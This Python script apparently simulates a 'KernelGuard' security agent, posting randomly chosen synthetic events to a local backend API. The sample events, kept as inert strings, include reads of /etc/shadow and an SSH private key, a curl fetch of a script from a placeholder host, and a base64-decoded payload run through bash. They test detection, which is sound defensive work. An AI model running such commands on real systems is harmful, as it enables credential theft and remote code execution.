```python
import os
import random
import time
import logging
import requests

from datetime import datetime, timezone


# --------------------------------------------------
# CONFIGURATION
# --------------------------------------------------

API_URL = os.getenv(
    "API_URL",
    "http://localhost:8000"
).rstrip("/")

API_KEY = os.getenv("AGENT_API_KEY", "")

EVENT_ENDPOINT = f"{API_URL}/api/v1/events"

HEADERS = {
    "X-API-Key": API_KEY,
    "Content-Type": "application/json"
}

SEND_INTERVAL = max(
    2,
    int(os.getenv("SIMULATOR_INTERVAL", "3"))
)

REQUEST_TIMEOUT = 8


# --------------------------------------------------
# LOGGING
# --------------------------------------------------

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s"
)

logger = logging.getLogger("KernelGuard-Simulator")


# --------------------------------------------------
# SAMPLE SECURITY EVENTS
# --------------------------------------------------

SAMPLES = [
    {
        "event_type": "process_exec",
        "comm": "python3",
        "details": "python3 worker.py",
        "pid": 1201
    },
    {
        "event_type": "file_open",
        "comm": "cat",
        "details": "/etc/hostname",
        "pid": 1202
    },
    {
        "event_type": "file_open",
        "comm": "python3",
        "details": "/etc/shadow",
        "pid": 1203
    },
    {
        "event_type": "process_exec",
        "comm": "curl",
        "details": "curl https://example.invalid/demo.sh",
        "pid": 1204
    },
    {
        "event_type": "file_open",
        "comm": "ssh",
        "details": "/home/demo/.ssh/id_rsa",
        "pid": 1205
    },
    {
        "event_type": "process_exec",
        "comm": "bash",
        "details": "bash -c base64 -d payload.txt",
        "pid": 1206
    },
    {
        "event_type": "other",
        "comm": "systemd",
        "details": "Normal system activity",
        "pid": 1207
    }
]


# --------------------------------------------------
# EVENT GENERATOR
# --------------------------------------------------

def generate_event():

    sample = random.choice(SAMPLES)

    uid = (
        os.getuid()
        if hasattr(os, "getuid")
        else 1000
    )

    return {
        "timestamp": datetime.now(
            timezone.utc
        ).isoformat(),

        "event_type": sample["event_type"],

        "pid": sample["pid"],

        "ppid": 1,

        "uid": uid,

        "comm": sample["comm"],

        "details": sample["details"],

        "source": "simulator"
    }


# --------------------------------------------------
# SEND EVENT TO BACKEND
# --------------------------------------------------

def send_event(payload):

    try:

        response = requests.post(
            EVENT_ENDPOINT,
            json=payload,
            headers=HEADERS,
            timeout=REQUEST_TIMEOUT
        )

        response.raise_for_status()

        result = response.json()

        logger.info(
            "EVENT SENT | Type: %s | PID: %s | Event ID: %s",
            payload["event_type"],
            payload["pid"],
            result.get("event_id")
        )

        return True

    except requests.exceptions.HTTPError as exc:

        status = (
            exc.response.status_code
            if exc.response is not None
            else "unknown"
        )

        logger.error(
            "API ERROR | HTTP %s | %s",
            status,
            exc
        )

    except requests.exceptions.ConnectionError:

        logger.error(
            "CONNECTION ERROR | Backend unavailable: %s",
            API_URL
        )

    except requests.exceptions.Timeout:

        logger.error("REQUEST TIMEOUT")

    except requests.exceptions.RequestException as exc:

        logger.error("REQUEST FAILED | %s", exc)

    except ValueError:

        logger.error("INVALID JSON RESPONSE FROM BACKEND")

    return False


# --------------------------------------------------
# MAIN SIMULATOR
# --------------------------------------------------

def main():

    logger.info("======================================")
    logger.info("       KERNELGUARD SIMULATOR")
    logger.info("======================================")

    logger.info("API URL: %s", API_URL)

    if not API_KEY:

        logger.error(
            "AGENT_API_KEY is missing. "
            "Set the same secret as KERNELGUARD_API_KEY."
        )

        return

    logger.info("API authentication configured.")
    logger.info("Simulation interval: %s seconds", SEND_INTERVAL)
    logger.info("Starting runtime event simulation...")

    try:

        while True:

            event = generate_event()

            send_event(event)

            time.sleep(SEND_INTERVAL)

    except KeyboardInterrupt:

        logger.info("Simulator stopped by user.")

    except Exception:

        logger.exception("Unexpected simulator error.")


# --------------------------------------------------
# ENTRY POINT
# --------------------------------------------------

if __name__ == "__main__":

    main()
```
